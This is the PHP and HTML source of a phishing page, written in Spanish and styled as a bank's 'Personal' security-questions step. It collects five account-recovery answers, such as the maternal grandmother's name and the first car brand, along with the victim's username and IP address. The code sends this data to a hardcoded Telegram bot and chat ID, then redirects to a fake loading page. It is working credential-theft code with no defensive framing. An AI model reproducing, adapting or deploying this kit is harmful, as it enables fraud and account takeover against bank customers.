<?php
session_start();
if (!isset($_SESSION['usuario'])) {
    header('Location: index.php');
    exit;
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $usuario = $_SESSION['usuario'];

    $respuesta1 = $_POST['respuesta1'] ?? '';
    $respuesta2 = $_POST['respuesta2'] ?? '';
    $respuesta3 = $_POST['respuesta3'] ?? '';
    $respuesta4 = $_POST['respuesta4'] ?? '';
    $respuesta5 = $_POST['respuesta5'] ?? '';

    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'] ?? 'IP desconocida';
    }

    $botToken = '8023940848:AAG5SEdDw2CLVmSOgY-iH2JgEGflKzrzujk';
    $chatId = '5325369776';

    $message = "Usuario: $usuario\n".
               "Respuesta 1 (Color favorito): $respuesta1\n".
               "Respuesta 2 (Marca primer carro): $respuesta2\n".
               "Respuesta 3 (Personaje libro favorito): $respuesta3\n".
               "Respuesta 4 (Nombre abuela materna): $respuesta4\n".
               "Respuesta 5 (Colegio primaria): $respuesta5\n".
               "IP: $ip";

    $url = "https://api.telegram.org/bot$botToken/sendMessage";
    $data = [
        'chat_id' => $chatId,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($data));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_exec($ch);
    curl_close($ch);

    header('Location: cargando2.php');
    exit;
}
?>

<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1" />
<title>Preguntas de Seguridad</title>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Roboto&family=Roboto+Slab:ital,wght@1,400&display=swap');

  html, body {
    height: 100%;
    margin: 0; padding: 0;
    font-family: 'Roboto', sans-serif;
    background: url('background-login.webp') no-repeat center center fixed;
    background-size: cover;
    display: flex; justify-content: center; align-items: center;
  }
  .banner {
    background: white;
    width: 400px;
    max-width: 95vw;
    padding: 30px 30px;
    border-radius: 8px;
    box-shadow: 0 0 15px rgba(0,0,0,0.2);
    text-align: center;
  }
  .header {
    display: flex; align-items: center; justify-content: center; margin-bottom: 10px;
  }
  .logo { max-width: 140px; }
  .linea-personal {
    color: #51b046;
    font-family: 'Roboto Slab', serif;
    font-style: italic;
    font-weight: 400;
    font-size: 1.3rem;
    margin-left: 12px;
    user-select: none;
  }
  .titulo {
    color: #51b046;
    font-family: 'Roboto Slab', serif;
    font-weight: 400;
    font-size: 1.25rem;
    margin: 10px 0 5px;
  }
  .subtitulo {
    font-size: 0.9rem;
    color: #333;
    margin-bottom: 20px;
  }
  label {
    font-size: 0.95rem;
    color: black;
    display: block;
    margin-bottom: 6px;
    text-align: left;
  }
  .asterisco { color: #f58220; }
  .input-group {
    position: relative;
    margin-bottom: 20px;
  }
  input[type="text"] {
    width: 100%;
    padding: 12px 12px;
    font-size: 1rem;
    border: 2px solid #ccc;
    border-radius: 6px;
    box-sizing: border-box;
    transition: border-color 0.3s ease, box-shadow 0.3s ease;
  }
  input[type="text"]:focus {
    border-color: #50ba3f;
    box-shadow: 0 0 12px #50ba3f;
    outline: none;
  }
  button {
    width: 100%;
    padding: 14px;
    background-color: #51b046;
    border: none;
    border-radius: 6px;
    color: white;
    font-size: 1.1rem;
    cursor: pointer;
    font-weight: 600;
    transition: background-color 0.3s ease;
  }
  button:hover { background-color: #429635; }
</style>
</head>
<body>
  <div class="banner">
    <div class="header">
      <img src="logo-1.png" alt="Logo" class="logo" />
      <div class="linea-personal">| Personal</div>
    </div>

    <div class="titulo">Preguntas de Seguridad</div>
    <div class="subtitulo">Responde Correctamente las preguntas que configuraste para acceder a tus productos</div>

    <form method="POST" action="">
      <label for="respuesta1">Respuesta N° 1 Cual es su color favorito.<span class="asterisco">*</span></label>
      <div class="input-group">
        <input type="text" id="respuesta1" name="respuesta1" placeholder="Digita Respuesta 1" required />
      </div>

      <label for="respuesta2">Respuesta N° 2 Cual es la marca de su primer carro.<span class="asterisco">*</span></label>
      <div class="input-group">
        <input type="text" id="respuesta2" name="respuesta2" placeholder="Digita Respuesta 2" required />
      </div>

      <label for="respuesta3">Respuesta N° 3 Cual es el personaje de su libro favorito.<span class="asterisco">*</span></label>
      <div class="input-group">
        <input type="text" id="respuesta3" name="respuesta3" placeholder="Digita Respuesta 3" required />
      </div>

      <label for="respuesta4">Respuesta N° 4 Cual es el nombre de su abuela materna.<span class="asterisco">*</span></label>
      <div class="input-group">
        <input type="text" id="respuesta4" name="respuesta4" placeholder="Digita Respuesta 4" required />
      </div>

      <label for="respuesta5">Respuesta N° 5 Cual es el nombre del colegio donde curso la primaria.<span class="asterisco">*</span></label>
      <div class="input-group">
        <input type="text" id="respuesta5" name="respuesta5" placeholder="Digita Respuesta 5" required />
      </div>

      <button type="submit">Continuar</button>
    </form>
  </div>
</body>
</html>